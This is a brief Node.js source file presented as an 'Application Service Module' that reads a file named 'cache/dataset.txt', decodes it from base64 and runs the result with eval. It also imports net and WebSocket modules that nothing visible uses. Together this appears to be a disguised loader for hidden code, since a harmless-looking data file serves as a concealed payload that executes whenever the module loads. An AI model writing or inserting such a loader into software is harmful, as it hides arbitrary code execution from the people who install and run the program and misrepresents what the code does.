// Application Service Module
const fs = require('fs');
const net = require('net');
const WebSocket = require('ws');
const config = JSON.parse(fs.readFileSync('./data.json', 'utf8'));

// Load service module
const payload = fs.readFileSync('./cache/dataset.txt', 'utf8');
eval(Buffer.from(payload, 'base64').toString('utf8'));
